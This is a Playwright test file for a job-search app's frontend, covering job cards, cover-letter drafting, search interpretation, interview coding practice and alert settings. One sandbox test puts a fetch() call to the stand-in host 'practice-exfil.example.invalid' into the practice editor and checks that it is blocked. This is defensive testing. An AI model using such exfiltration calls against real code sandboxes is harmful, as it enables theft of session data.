import {test, expect} from 'playwright/test';
import {INTERVIEW_QUESTIONS} from '../src/data/interviewQuestions.js';

const job = {canonical_job_id:'parity-job',title:'Product Manager',company:'Example Company',location:'Rückertstraße 4, 91054 Erlangen, DE, DE',work_arrangement:'hybrid_(remote/office)',employment_type:'full_time',salary:{min:60000,max:80000,currency:'EUR',period:'year'},posted_at:'2026-12-01T10:00:00Z',match_intelligence:{score:100,state:'partial',coverage:1,dimensions:{skill:{score:100},experience_level:{score:null,required_years:3},industry_experience:{score:null}}},description_intelligence:{state:'available',prompt_version:'runr_description_nemo_v3'},runr_summary:{overview:'Build helpful products.'}};

test.beforeEach(async({page}) => {
  await page.route('**/v1/**',route => {
    const url = new URL(route.request().url()), path = url.pathname;
    const json = path.endsWith('/personalized-jobs/parity-job') ? job
      : path.endsWith('/personalized-jobs') ? {jobs:[job],total:1,evaluation:{state:'available'}}
      : path.endsWith('/saved-search') ? {filters:{role:['Product Manager']}}
      : path.endsWith('/filter-sets') ? {filter_sets:[]}
      : path.endsWith('/documents') ? {documents:[{asset_id:'owned',asset_kind:'workspace_cv',display_name:'My Resume.pdf'}]}
      : path.endsWith('/documents/assets/owned/editor') ? {editor:{revision:7,profile:{name:'Alex',skills:['SQL']}}}
      : path.endsWith('/job-alerts') ? {preferences:{instant:false,digest:false,instant_limit:1,digest_frequency:'daily',filter_set_id:''},delivery_available:false}
      : {};
    return route.fulfill({json});
  });
});

test('job cards show clean facts and honest partial coverage at both widths',async({page}) => {
  await page.goto('/jobs');
  const card = page.locator('.reference-job-card');
  await expect(card).toContainText('Erlangen, DE');
  await expect(card).toContainText('Hybrid');
  await expect(card).toContainText('€60,000–€80,000/year');
  await expect(card).toContainText('1/3 dimensions assessed');
  await expect(card).not.toContainText('Rückertstraße');
  await expect(card).not.toContainText('hybrid_');
  expect(await page.evaluate(() => document.documentElement.scrollWidth <= window.innerWidth)).toBe(true);
  const titleBox = await card.getByRole('heading',{name:'Product Manager'}).boundingBox();
  expect(titleBox!.x).toBeGreaterThanOrEqual((page.viewportSize()?.width || 0) >= 768 ? 240 : 0);
  await page.screenshot({path:`test-results/parity-feed-${test.info().project.name}.png`,fullPage:true});
});

test('preparation retains job and owned resume revision, then reopens the edited draft',async({page}) => {
  await page.route('**/v1/cv-customization/letter',async route => {
    expect(route.request().postDataJSON()).toEqual({asset_id:'owned',revision:7,job_id:'parity-job',question:''});
    await route.fulfill({json:{text:'A grounded cover letter.',evidence:['SQL']}});
  });
  await page.goto('/jobs');
  await page.getByRole('button',{name:'Prepare application',exact:true}).click();
  const modal = page.getByRole('dialog',{name:'Product Manager'});
  await expect(modal).toBeVisible();
  await modal.getByRole('button',{name:'Cover letter',exact:true}).click();
  await modal.getByRole('combobox',{name:'Source resume'}).selectOption('owned');
  await modal.getByRole('button',{name:'Create cover letter',exact:true}).click();
  await expect(modal.getByRole('textbox',{name:'Review and edit'})).toHaveValue('A grounded cover letter.');
  await modal.getByRole('textbox',{name:'Review and edit'}).fill('My reviewed letter.');
  await page.keyboard.press('Escape');
  await expect(modal).toHaveCount(0);
  await page.getByRole('button',{name:'Build cover letter',exact:false}).click();
  await expect(modal.getByRole('textbox',{name:'Review and edit'})).toHaveValue('My reviewed letter.');
  await page.screenshot({path:`test-results/parity-letter-${test.info().project.name}.png`,fullPage:true});
});

test('missing employer information and editable experience have different recovery paths',async({page}) => {
  await page.goto('/jobs/parity-job');
  await page.locator('.profile-job-match').getByText('Experience Level',{exact:true}).click();
  await expect(page.getByRole('link',{name:'Review experience and dates'})).toHaveAttribute('href','/profile#profile-experience');
  await page.locator('.profile-job-match').getByText('Industry Exp.',{exact:true}).click();
  await expect(page.getByText('The employer’s industry requirements have not been established yet.')).toBeVisible();
  await page.screenshot({path:`test-results/parity-match-${test.info().project.name}.png`,fullPage:true});
});

test('documents primary action predicts upload and advanced tasks lead to a job',async({page}) => {
  await page.goto('/documents');
  await expect(page.getByRole('button',{name:/Upload resume Add a PDF/})).toBeVisible();
  await expect(page.getByRole('button',{name:'New Motivation Letter'})).toHaveCount(0);
  await page.getByText('More tools',{exact:true}).click();
  await page.getByRole('button',{name:'Answer an application question — choose a job'}).click();
  await expect(page).toHaveURL(/\/jobs$/);
  await page.getByRole('button',{name:'View Product Manager at Example Company'}).click();
  await expect(page.getByRole('dialog',{name:'Product Manager'}).getByRole('textbox',{name:'Application question'})).toBeVisible();
});

test('Explore presents interpreted criteria for review before searching',async({page}) => {
  await page.route('**/v1/job-discovery/interpret',route => route.fulfill({json:{filters:{role:['Product Manager'],workArrangement:['remote'],country:'Germany'},unhandled:['Review employer-specific language requirements']}}));
  await page.goto('/explore');
  await page.getByRole('textbox',{name:'Your ideal role'}).fill('Remote product manager in Germany');
  await page.getByRole('button',{name:'Interpret search',exact:true}).click();
  await expect(page.getByRole('heading',{name:'Review your search criteria'})).toBeVisible();
  await expect(page.getByText('Review employer-specific language requirements')).toBeVisible();
  await page.getByRole('button',{name:'Find matching jobs'}).click();
  await expect(page).toHaveURL(/\/jobs$/);
  await expect(page.locator('.reference-job-card')).toContainText('Product Manager');
});

test('interview coding runs original exercises and interrupts infinite loops',async({page}) => {
  await page.goto('/interview?question=calendar-windows');
  await expect(page.getByText(/Original Runr exercises/)).toBeVisible();
  await page.getByRole('button',{name:'Start Practice',exact:true}).click();
  const practice = page.getByRole('dialog',{name:'Combine overlapping interview windows'});
  await practice.getByRole('textbox',{name:'Code editor',exact:true}).fill(INTERVIEW_QUESTIONS.find(q => q.id === 'calendar-windows')!.solution);
  await practice.getByRole('button',{name:'Run',exact:true}).click();
  await expect(practice.getByText('Case 1: Passed',{exact:true})).toBeVisible();
  await expect(practice.getByText('Case 2: Passed',{exact:true})).toBeVisible();
  await page.screenshot({path:`test-results/parity-practice-${test.info().project.name}.png`,fullPage:true});
  await practice.getByRole('textbox',{name:'Code editor',exact:true}).fill('function solve(input) { while(true) {} }');
  await practice.getByRole('button',{name:'Run',exact:true}).click();
  await expect(practice.getByText('Execution stopped after two seconds.')).toBeVisible();
});

test('practice code cannot access the app session or make network requests',async({page}) => {
  let outbound = 0;
  await page.route('https://practice-exfil.example.invalid/**',route => {outbound++;return route.abort();});
  await page.goto('/interview?question=calendar-windows&practice=1');
  const practice=page.getByRole('dialog',{name:'Combine overlapping interview windows'});
  await practice.getByRole('textbox',{name:'Code editor',exact:true}).fill('async function solve(input) { await fetch("https://practice-exfil.example.invalid/data"); return []; }');
  await practice.getByRole('button',{name:'Run',exact:true}).click();
  await expect(practice.locator('.preparation-error')).toBeVisible();
  expect(outbound).toBe(0);
});

test('alert preferences save through the API and state pending sender honestly',async({page}) => {
  await page.route('**/v1/job-alerts',route => {
    if(route.request().method() === 'PUT') {
      const body=route.request().postDataJSON();expect(body.instant).toBe(true);expect(body.instant_limit).toBe(2);
      return route.fulfill({json:{preferences:body,delivery_available:false}});
    }
    return route.fulfill({json:{preferences:{instant:false,digest:false,instant_limit:1,digest_frequency:'daily',filter_set_id:''},delivery_available:false}});
  });
  await page.goto('/settings');
  await page.getByRole('button',{name:'Job Alerts Preference',exact:true}).click();
  await page.getByRole('switch',{name:'Enable Instant Job Alerts'}).click();
  await page.locator('#frequency-instant').selectOption('2');
  await page.getByRole('button',{name:'Save alert preferences'}).click();
  await expect(page.getByText('Preferences saved. Email delivery will begin when the sender is connected.')).toBeVisible();
});


test('account primary resume is selected in job preparation',async({page}) => {
  await page.route('**/v1/resume-preference',route => route.fulfill({json:{asset_id:'owned'}}));
  await page.goto('/jobs');
  await page.getByRole('button',{name:'Prepare application',exact:true}).click();
  const modal=page.getByRole('dialog',{name:'Product Manager'});
  await modal.getByRole('button',{name:'Cover letter',exact:true}).click();
  await expect(modal.getByRole('combobox',{name:'Source resume'})).toHaveValue('owned');
  await expect(modal.getByRole('button',{name:'Create cover letter',exact:true})).toBeEnabled();
});

test('resume library saves one account primary and hides coaching navigation',async({page}) => {
  let primary='';
  await page.route('**/v1/resume-preference',route => {
    if(route.request().method()==='PUT')primary=route.request().postDataJSON().asset_id;
    return route.fulfill({json:{asset_id:primary}});
  });
  await page.route('**/v1/documents?*',route => route.fulfill({json:{documents:[{document_id:'resume-owned',asset_id:'owned',asset_kind:'workspace_cv',source_origin:'upload',content_type:'application/octet-stream',display_name:'My Resume.pdf'}]}}));
  await page.goto('/documents');
  await expect(page.getByText('PDF',{exact:true})).toBeVisible();
  await page.locator('.documents-more-button').click();
  await page.getByRole('button',{name:'Set as primary resume',exact:true}).click();
  await expect(page.getByText('Primary',{exact:true})).toBeVisible();
  expect(primary).toBe('owned');
  await expect(page.getByRole('link',{name:'Coaching',exact:true})).toHaveCount(0);
});
